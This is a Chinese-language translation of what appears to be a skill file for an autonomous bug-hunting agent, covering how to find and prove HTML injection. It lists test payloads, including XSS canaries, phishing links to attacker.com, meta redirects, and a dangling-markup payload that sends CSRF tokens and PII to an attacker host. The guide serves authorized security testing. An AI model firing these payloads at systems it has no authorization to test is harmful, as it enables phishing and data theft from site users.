---
name: hunt-html-injection
description: "Hunt HTML Injection — user-supplied input is rendered as raw HTML in the response without sanitisation, allowing an attacker to inject arbitrary HTML tags (but not necessarily JavaScript). Lower severity than XSS but enables phishing, UI manipulation, and credential harvesting via injected forms. Use when testing text-display surfaces (search results, profile fields, comments, error messages, feedback forms). For markup that executes JavaScript, escalate to hunt-xss."
sources: hackerone_public, public_research
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-html-injection/SKILL.md](../../../../skills/hunt-html-injection/SKILL.md)

## 什么是 HTML 注入

当用户输入未经过转义就被插入页面的 HTML 中时，即发生 HTML 注入，注入的标签会被浏览器作为标记渲染，而不是作为字面文本显示。与 XSS 不同，注入内容不需要 JavaScript 执行，注入 `<b>`、`<h1>`、`<a>`、`<img>` 或 `<form>` 标签就足够了。

**要明确证明影响，升级为携带唯一数字 canary 的主动向量**，例如 `"><img src=x onerror=alert(91234)>` 或 `<svg onload=alert(91234)>`。使用有辨识度的 4 位以上数字（而不是 `alert(1)`）可将你的反射注入与练习页面自身提示文本中嵌入的示例 payload 区分开来。证明 = 带有你 canary 的原始、未转义向量出现在响应中。

**影响：**

- 通过注入的 `<form>` 或 `<a href="attacker.com">` 标签进行钓鱼
- UI 篡改，`<h1>HACKED</h1>` 会在页面上直观渲染
- 通过注入的登录表单收集凭据
- 通过 `<meta http-equiv="refresh">` 实施重定向
- 通往 XSS 的跳板（WAF 可能拦截 `<script>`，但不会拦截 `<img onerror>`）
- **悬空标记（dangling-markup）数据外带**，即使 `<script>` 和事件处理器被过滤，一个*未终止*的标签仍可捕获其后渲染的页面内容。注入 `<img src='//attacker.tld/log?html=`（不含闭合引号/`>`）；浏览器会将直到下一个 `'` 之间的所有内容都视为 URL，从而将注入点之后渲染的任何 CSRF 令牌、密钥或 PII 泄露到你的服务器。在全 XSS 被拦截但原始 `<` 被反射的场景中有效。
- **邮件/通知上下文注入**，未转义反射到事务性邮件（注册确认、管理员告警、客服聊天记录）中的字段，会将注入的 `<a>`/`<img>`/悬空标记渲染到*收件人*的收件箱中，这是 Web UI 无法触达的受众，且往往是 HTML 唯一未经过滤渲染的地方。注入到姓名/主题/评论中，然后读取原始邮件源码。已披露类别：<https://hackerone.com/reports/1935628>、<https://hackerone.com/reports/3556892>。

## 攻击面

任何被反射或存储、随后在 HTML 上下文中显示的输入：

- 搜索框（`?q=`）
- 评论、反馈、评价
- 个人资料字段（姓名、简介、用户名）
- 错误消息（`?error=`、`?message=`）
- 联系表单的主题/正文
- 管理员可见字段（工单标题、日志中的用户名）

## 自主测试优先级

**注入一个可识别的 HTML 标签，并带上唯一的 canary 字符串。响应中出现未转义的尖括号 = 注入已确认。**

**模式 1 — 基础 HTML 标签注入：**

```
<b>CANARY</b>
"><b>CANARY</b>
```

使用唯一字符串作为 CANARY（本次测试运行中独有的内容）。**证明：** 响应包含 `<b>CANARY`，且带有字面 `<` 尖括号，而不是 `&lt;b&gt;CANARY`。正确编码的应用会将 `<` 转义为 `&lt;`。

**当 `<b>` 被过滤时，尝试多种标签类型：**

- `<h1>CANARY</h1>` — 标题标签（通常过滤较少）
- `<img src=x onerror=CANARY>` — 属性上下文
- `<a href="https://attacker.com">click</a>` — 链接注入（钓鱼证明）

**存储型注入：** 注入到存储端点，然后 GET 该值显示所在的页面并检查是否存在未转义标签。

**立即升级：** 如果 `<b>` 注入有效，尝试 `<script>alert(1)</script>`，同一未净化输入可能允许完整 XSS。

## 证明

当注入的标签以带字面 `<` 尖括号（未被 HTML 编码）的形式出现在响应体中时即确认。安全的应用渲染 `&lt;b&gt;CANARY&lt;/b&gt;`；存在漏洞的应用渲染 `<b>CANARY</b>`。

## 区分 HTML 注入与 XSS

- HTML 注入：`<b>text</b>` 在浏览器中渲染为**文本**，不需要执行 JS。
- XSS：`<script>alert(1)</script>` 执行 JavaScript。

某些 WAF 会拦截 `<script>` 但放行 `<b>` 或 `<img>`，先从非 script 标签开始，再逐步升级。
